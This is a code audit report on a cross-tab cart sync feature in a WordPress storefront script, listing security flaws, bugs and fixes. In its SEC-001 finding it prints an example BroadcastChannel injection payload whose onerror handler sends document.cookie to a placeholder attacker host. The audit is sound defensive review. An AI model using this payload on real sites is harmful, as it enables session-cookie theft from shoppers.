# Code Audit Report
**Branch/Feature:** `feat/cross-tab-cart-sync` (`ef02222cc`)
**Date:** 2026-06-12
**Stack:** Vanilla JS (WordPress frontend, no framework)
**Files audited:** 1 (`resources/public/globals/Cart/FluentCartCart.js`) + related (`FluentCartApp.js`)

---

## Summary

| Category | Critical | High | Medium | Low | Total |
|----------|----------|------|--------|-----|-------|
| Security | 0 | 2 | 1 | 1 | 4 |
| Bugs | 0 | 4 | 1 | 2 | 7 |
| Optimization | 0 | 0 | 2 | 5 | 7 |
| Traceability | 0 | 2 | 2 | 0 | 4 |
| **Total** | **0** | **8** | **6** | **8** | **22** |

---

## Critical & High Priority (fix before merge)

### SEC-001: BroadcastChannel receiver trusts any same-origin sender
- **Severity:** HIGH
- **File:** `FluentCartCart.js:43–47`
- **Description:** `BroadcastChannel` is a same-origin API, but "same-origin" means any page under the same `scheme://host:port` — including any other plugin's frontend JS, a stored-XSS payload in a comment, a contact form, or a page-builder widget. Any same-origin script can open the same channel and post a crafted message. The receiver checks only `event.data.type` and has no authenticity gate.
- **Code:**
  ```js
  FluentCartCart.#channel.onmessage = function (event) {
      if (event.data && event.data.type) {   // type only — no sender/token check
          ref.#applyCrossTabUpdate(event.data);
      }
  };
  ```
- **Exploit:** Any same-origin XSS can inject into a victim tab:
  ```js
  const ch = new BroadcastChannel('fluent_cart_cart:' + location.origin);
  ch.postMessage({ type: 'cart_updated', cart_data: [], fragments: [{
      selector: '[data-fluent-cart-cart-drawer-container]',
      content: '<div data-fluent-cart-cart-drawer-container><img src=x onerror="fetch(\'//attacker/?\'+document.cookie)"></div>'
  }]});
  ```
- **Fix:** Stamp every outgoing message with a per-browser-session token from `localStorage` and reject messages that do not carry it:
  ```js
  // Boot (once, before any BroadcastChannel use)
  if (!localStorage.getItem('fc_bc_token')) {
      localStorage.setItem('fc_bc_token', crypto.randomUUID());
  }
  // Sender
  FluentCartCart.#channel.postMessage({ _token: localStorage.getItem('fc_bc_token'), type: '...', ... });
  // Receiver
  if (!event.data || event.data._token !== localStorage.getItem('fc_bc_token')) return;
  ```

---

### SEC-002: `insertAdjacentHTML` with unvalidated BroadcastChannel payload
- **Severity:** HIGH
- **File:** `FluentCartCart.js:71`
- **Description:** When a cross-tab `cart_updated` message arrives and the drawer does not yet exist in the DOM, `fragment.content` from the channel payload is written directly to `document.body`. Until SEC-001 is fixed, this is the primary HTML-injection surface.
- **Code:**
  ```js
  document.body.insertAdjacentHTML('beforeend', fragment.content);  // line 71
  ```
- **Fix:** This becomes non-exploitable once SEC-001's token check is in place. For defence-in-depth, also validate the payload structure (fragment.content is a string, fragment.selector is a known value).

---

### BUG-001: `cart_cleared` fires on server warning responses, incorrectly emptying other tabs' carts
- **Severity:** HIGH
- **File:** `FluentCartCart.js:124`, `FluentCartCart.js:328`
- **Description:** `broadcastCartUpdate` sends `cart_cleared` whenever `data.length === 0`. However `resolve([])` is called on line 328 for *any* non-data response — including stock warnings ("Only 2 in stock"). Tab B receives `cart_cleared` and empties its cart display even though the cart was not cleared; the item still exists.
- **Code:**
  ```js
  // Line 328 — toast + resolve([]) for a warning message
  resolve([]);

  // Line 377 — called after resolve, data.length === 0 → broadcasts cart_cleared
  FluentCartCart.broadcastCartUpdate(data, capturedFragments);

  // Line 124 — treats empty array as cleared
  if (!cartData || cartData.length === 0) {
      FluentCartCart.#channel.postMessage({ type: 'cart_cleared' });
  }
  ```
- **Fix:** The PHP response should include an explicit `cart_status` field (`'cleared'` vs `'unchanged'`). The JS should only broadcast `cart_cleared` when the server explicitly signals it, not by inferring from an empty array. At minimum, only broadcast when `response.data?.cart` exists and confirms the cart is empty, not on any `resolve([])`.

---

### BUG-002: Direct write to `window.fluentcart_drawer_vars` without null guard
- **Severity:** HIGH
- **File:** `FluentCartCart.js:56–57`, `FluentCartCart.js:113–114`
- **Description:** The new cross-tab handler writes directly into `window.fluentcart_drawer_vars.cart_item_count` and `.cart_total_quantity`. The class itself reads this global with optional chaining (`?.`) on lines 12–15, acknowledging it may not exist. On any page where the PHP does not inject `fluentcart_drawer_vars` (admin bar, non-shop page with shared script), a cross-tab message throws `TypeError: Cannot set properties of undefined`.
- **Code:**
  ```js
  window.fluentcart_drawer_vars.cart_item_count = distinctCount;   // line 56 — no null guard
  window.fluentcart_drawer_vars.cart_total_quantity = totalQty;    // line 57
  ```
- **Fix:**
  ```js
  if (window.fluentcart_drawer_vars) {
      window.fluentcart_drawer_vars.cart_item_count = distinctCount;
      window.fluentcart_drawer_vars.cart_total_quantity = totalQty;
  }
  ```

---

### BUG-003: `[data-cart-badge-count]` elements (mini-cart / header badge) never updated on cross-tab events
- **Severity:** HIGH
- **File:** `FluentCartCart.js:97–105`, `FluentCartCart.js:115–116`
- **Description:** The existing `#updateBadgeCounts(distinctCount, totalQty)` method (line 637) targets `[data-cart-badge-count]` elements and respects the `data-cart-count-mode` attribute (`distinct_products` vs `total_quantity`). The new `#applyCrossTabUpdate` bypasses this method and hard-codes `.fct-cart-badge-count` (a CSS class on the drawer badge only). All header/mini-cart badges that use `[data-cart-badge-count]` remain stale after a cross-tab update. Badges set to `total_quantity` mode also get the wrong number since the mode-aware logic is skipped entirely.
- **Code:**
  ```js
  // New code — wrong selector, bypasses mode logic
  document.querySelectorAll('.fct-cart-badge-count').forEach(el => {
      el.textContent = distinctCount.toString();
  });

  // Existing method that should be called instead
  #updateBadgeCounts(distinctCount, totalQty) {
      document.querySelectorAll('[data-cart-badge-count]').forEach(el => {
          const mode = el.dataset.cartCountMode || 'distinct_products';
          el.textContent = (mode === 'total_quantity' ? totalQty : distinctCount).toString();
      });
  }
  ```
- **Fix:** Call `this.#updateBadgeCounts(distinctCount, totalQty)` in both the `cart_updated` and `cart_cleared` branches in addition to (or replacing) the manual `.fct-cart-badge-count` update.

---

### BUG-004: `cart_cleared` path does not reset price display (`updateCartTotalPrice` not called)
- **Severity:** HIGH
- **File:** `FluentCartCart.js:111–119`
- **Description:** The `cart_updated` branch calls `this.updateCartTotalPrice(cartData)` (line 58), which updates all `[data-fluent-cart-cart-total-price]` elements. The `cart_cleared` branch omits this call. `#renderView()` hides `[data-fluent-cart-cart-total-wrapper]` via `display:none`, which masks the bug visually — but any price element outside that wrapper, or when the drawer is re-opened before a full page reload, still shows the old non-zero total.
- **Code:**
  ```js
  if (payload.type === 'cart_cleared') {
      this.#cartData = [];
      window.fluentcart_drawer_vars.cart_item_count = 0;
      window.fluentcart_drawer_vars.cart_total_quantity = 0;
      document.querySelectorAll('.fct-cart-badge-count').forEach(el => {
          el.textContent = '0';
      });
      // Missing: this.updateCartTotalPrice([]);
      this.#renderView();
  }
  ```
- **Fix:** Add `this.updateCartTotalPrice([]);` before `this.#renderView()` on line 118.

---

### BUG-005: Fragment replace uses `innerHTML` instead of `outerHTML` — outer element attributes dropped
- **Severity:** HIGH
- **File:** `FluentCartCart.js:78–84`
- **Description:** The existing `#updateCart` path replaces fragments via `element.outerHTML = fragment.content` (line 294), which replaces the entire element including its tag and all attributes. The new `#applyCrossTabUpdate` path wraps the content in a temp `<div>`, reads `firstElementChild.innerHTML`, then sets `element.innerHTML = newEl.innerHTML` — which only replaces the children. Any attributes on the root element of the fragment (`aria-label`, `data-*` bindings, `class`) are silently dropped. For fragments where the root element IS the selector (e.g. `[data-fluent-cart-cart-total-wrapper]`), the receiving tab ends up with stale attributes. Additionally: when `fragment.content` is an empty string (`newEl` is null), the originating tab removes the element via `outerHTML = ''` but the receiving tab silently skips the update (the `if (newEl)` guard at line 82).
- **Code:**
  ```js
  // New (cross-tab path) — line 78-84
  const tmp = document.createElement('div');
  tmp.innerHTML = fragment.content;
  const newEl = tmp.firstElementChild;
  if (newEl) {
      element.innerHTML = newEl.innerHTML;  // drops outer tag attributes
  }

  // Existing (direct XHR path) — line 294
  element.outerHTML = fragment.content;  // replaces full element
  ```
- **Fix:** Use `element.outerHTML = fragment.content;` to match the originating-tab path. Handle the empty-string case explicitly: if `fragment.content` is blank, remove the element.

---

## Medium Priority (fix soon)

### SEC-003: `innerHTML` assignment can execute inline event handlers from channel payload
- **Severity:** MEDIUM
- **File:** `FluentCartCart.js:80, 83`
- **Description:** Assigning to `innerHTML` does not execute `<script>` tags, but does execute inline event handlers (`onerror`, `onload`, etc.) on parsed elements when rendered. This is a secondary concern gated entirely on SEC-001 — fix that first. For defence-in-depth, prefer `element.replaceWith(newEl)` which moves the already-parsed node without re-serialising.
- **Fix:**
  ```js
  element.replaceWith(newEl);  // moves parsed node, avoids innerHTML re-parse
  ```

---

### BUG-006: Receiving tab open drawer shows stale item rows after `cart_updated`
- **Severity:** MEDIUM
- **File:** `FluentCartCart.js:65–86`
- **Description:** The fragment loop intentionally skips replacing the drawer container when it already exists (to preserve open/closed state). But this means a tab with the drawer already open never receives updated item rows (quantities, removed items). Badge counts and total price update correctly, but the row HTML (product card, quantity input) stays frozen at the pre-update state until the page reloads.
- **Code:** The `return` at line 75 skips the drawer-container fragment on existing drawers with no fallback for inner fragments.
- **Fix:** The server should send individual item-row fragments in addition to the full container fragment. The JS should apply item-level fragment updates even when the container itself is preserved.

---

### OPT-001: Fragment loop duplicated with divergent replace strategy
- **Severity:** MEDIUM
- **File:** `FluentCartCart.js:65–86` vs `FluentCartCart.js:288–304`
- **Description:** Two fragment-apply loops exist in the class with the same structure but different `replace` semantics (`outerHTML` vs `innerHTML`). Future changes to fragment handling (new types, error recovery, escaping) must be applied in both places. No shared helper exists.
- **Fix:** Extract `#applyFragments(fragments, { preserveDrawer = false } = {})` and call it from both `#updateCart` and `#applyCrossTabUpdate`. The `preserveDrawer` flag switches between the two replace strategies.

---

### OPT-002: Channel scoped to `origin` only — subdirectory WP installs share the channel
- **Severity:** MEDIUM
- **File:** `FluentCartCart.js:41`
- **Description:** `window.location.origin` is identical for all WP installs on the same host regardless of path. Two separate stores at `https://example.com/shop1` and `https://example.com/shop2` will cross-contaminate each other's cart broadcasts. The channel name should include the WP site path/base URL.
- **Code:**
  ```js
  new BroadcastChannel('fluent_cart_cart:' + window.location.origin);  // wrong for subdirs
  ```
- **Fix:**
  ```js
  const siteBase = window.fluentCartRestVars?.site_url || window.location.origin;
  new BroadcastChannel('fluent_cart_cart:' + siteBase);
  ```

---

### OPT-003: No guard against `#setupCrossTabSync` running with an existing channel (double-init leaks)
- **Severity:** MEDIUM
- **File:** `FluentCartCart.js:39–48`
- **Description:** `#setupCrossTabSync` assigns to `FluentCartCart.#channel` without checking if one already exists. If the singleton guard is ever bypassed (testing, import from two bundles), a second `init()` call would open a new channel, overwrite the static field, orphan the first channel's `onmessage` handler, and leak the old `BroadcastChannel` without closing it.
- **Fix:**
  ```js
  #setupCrossTabSync() {
      if (typeof BroadcastChannel === 'undefined') return;
      if (FluentCartCart.#channel) return;  // add this guard
      FluentCartCart.#channel = new BroadcastChannel(...);
      ...
  }
  ```

---

## Low Priority (tech debt / nice to have)

### OPT-004: `document.querySelector(drawerSelector)` called inside forEach loop
- **Severity:** LOW
- **File:** `FluentCartCart.js:66–70`
- **Code:** Both the constant string and the DOM query are re-evaluated per iteration.
- **Fix:** Hoist `const drawerSelector` and `const drawerContainerExists = !!document.querySelector(drawerSelector)` above the `forEach` call.

---

### OPT-005: `const ref = this` pattern — use arrow function instead
- **Severity:** LOW
- **File:** `FluentCartCart.js:42–46`
- **Code:** `const ref = this; FluentCartCart.#channel.onmessage = function(event) { ref.#applyCrossTabUpdate(...) }`
- **Fix:** `FluentCartCart.#channel.onmessage = (event) => { this.#applyCrossTabUpdate(...) }`

---

### OPT-006: Origin suffix on channel name is non-functional
- **Severity:** LOW
- **File:** `FluentCartCart.js:41`
- **Description:** Appending `window.location.origin` looks like a security scope guard but BroadcastChannel is already same-origin. It adds no isolation and misleads future readers. Absorbed into OPT-002's fix.

---

### OPT-007: Double-rAF adds an unnecessary frame when restoring transitions
- **Severity:** LOW
- **File:** `FluentCartCart.js:88–93`
- **Description:** The second `requestAnimationFrame` adds a full extra frame (~16 ms) of latency for no observable benefit. A single `rAF` is sufficient to schedule the style restore after the current paint. Also: `drawerEl`/`overlayEl` are captured before fragment injection; if the drawer is freshly inserted, these refs are `null` and the transition suppression was never applied — the newly inserted drawer will animate in.
- **Fix:** Single `rAF` + re-query inside the callback for newly inserted elements.

---

### OPT-008: Count derivation (`distinctCount`, `totalQty`) copy-pasted from `#updateCart`
- **Severity:** LOW
- **File:** `FluentCartCart.js:52–54` vs `FluentCartCart.js:272–273`
- **Fix:** Extract into `#deriveCartCounts(cartData)` returning `{ distinctCount, totalQty }`.

---

---

## Traceability Matrix

### Layer: Cross-tab message → DOM

| Element | File:Line | Calls | Target Exists | Signature Match | Status |
|---------|-----------|-------|---------------|-----------------|--------|
| `BroadcastChannel('fluent_cart_cart:...')` | :41 | same channel in all tabs | YES | YES | OK |
| `onmessage → #applyCrossTabUpdate` | :43–47 | private method | YES | YES | **PARTIAL** (no token check) |
| `cart_updated → updateCartTotalPrice` | :58 | public method | YES | YES | OK |
| `cart_updated → #updateBadgeCounts` | :97–105 | NOT called | — | — | **BROKEN** (bypassed) |
| `cart_updated → insertAdjacentHTML` | :71 | DOM API | YES | YES | **PARTIAL** (unvalidated content) |
| `cart_updated → element.innerHTML` | :83 | DOM API | YES | YES | **BROKEN** (should be outerHTML) |
| `cart_cleared → updateCartTotalPrice` | :111–119 | NOT called | — | — | **BROKEN** (missing) |
| `cart_cleared → #updateBadgeCounts` | :115–116 | NOT called | — | — | **BROKEN** (bypassed) |
| `broadcastCartUpdate ← #updateCart` | :377 | static method | YES | YES | **PARTIAL** (false-clear on warn) |

---

## Positive Observations

- **BroadcastChannel is not delivered to the posting tab** — the code correctly relies on this spec behaviour; no double-application of cart state.
- **Null guard on `BroadcastChannel` existence** (`typeof BroadcastChannel === 'undefined'`) — correct graceful degradation for older browsers/Safari < 15.4.
- **Channel guard in `broadcastCartUpdate`** (`if (!FluentCartCart.#channel) return`) — safe no-op when the feature is unavailable or `init()` was skipped.
- **Transition suppression around fragment injection** — thoughtful UX: disabling CSS transitions during cross-tab updates prevents jarring animations on receiving tabs.
- **Cold-page drawer insertion** — the logic to insert the drawer on a tab that had no cart DOM (`insertAdjacentHTML`) and immediately call `closeModal()` is conceptually correct.
- **`fragments || []` normalisation** in `broadcastCartUpdate` — safe handling of null fragments.

---

## Action Items (grouped for sub-agent execution)

### Group 1: Security Fixes (High)
- [ ] **SEC-001**: Add `localStorage`-based session token to outgoing BroadcastChannel messages; reject incoming messages without matching token — `FluentCartCart.js:39–47`
- [ ] **SEC-002**: Add payload structure validation in `#applyCrossTabUpdate` before any DOM write — `FluentCartCart.js:50–86`

### Group 2: Bug Fixes — Cart State (High)
- [ ] **BUG-001**: Only broadcast `cart_cleared` when the server explicitly confirms the cart is empty, not when `data.length === 0` from any `resolve([])` — `FluentCartCart.js:124, :328`
- [ ] **BUG-002**: Add null guard on `window.fluentcart_drawer_vars` before writing to it in `#applyCrossTabUpdate` — `FluentCartCart.js:56–57, :113–114`
- [ ] **BUG-004**: Add `this.updateCartTotalPrice([])` in the `cart_cleared` branch before `#renderView()` — `FluentCartCart.js:117`

### Group 3: Bug Fixes — DOM Correctness (High)
- [ ] **BUG-003**: Replace inline `.fct-cart-badge-count` update with `this.#updateBadgeCounts(distinctCount, totalQty)` in both `cart_updated` and `cart_cleared` branches — `FluentCartCart.js:97–105, :115–116`
- [ ] **BUG-005**: Change `element.innerHTML = newEl.innerHTML` to `element.outerHTML = fragment.content` to match the originating-tab path; handle empty `fragment.content` by removing the element — `FluentCartCart.js:78–84`

### Group 4: Medium Fixes
- [ ] **OPT-001**: Extract `#applyFragments(fragments, { preserveDrawer })` shared method — `FluentCartCart.js:65–86, :288–304`
- [ ] **OPT-002**: Use `window.fluentCartRestVars.site_url` (or equivalent) instead of `window.location.origin` for BroadcastChannel name — `FluentCartCart.js:41`
- [ ] **OPT-003**: Add `if (FluentCartCart.#channel) return` guard at top of `#setupCrossTabSync` — `FluentCartCart.js:39`
- [ ] **BUG-006**: Investigate server-side support for item-level fragments so open drawers update row content on cross-tab events

### Group 5: Low Priority / Tech Debt
- [ ] **OPT-004**: Hoist `drawerSelector` constant and `querySelector` out of the `forEach` loop — `FluentCartCart.js:66–70`
- [ ] **OPT-005**: Replace `const ref = this` + `function` with an arrow function in `#setupCrossTabSync` — `FluentCartCart.js:42–46`
- [ ] **OPT-007**: Replace double-`requestAnimationFrame` with single `rAF`; re-query elements inside callback — `FluentCartCart.js:88–93`
- [ ] **OPT-008**: Extract `#deriveCartCounts(cartData)` helper to eliminate duplicated count derivation — `FluentCartCart.js:52–54`
- [ ] **SEC-003** (defence-in-depth): Replace `element.innerHTML = newEl.innerHTML` with `element.replaceWith(newEl)` — `FluentCartCart.js:83`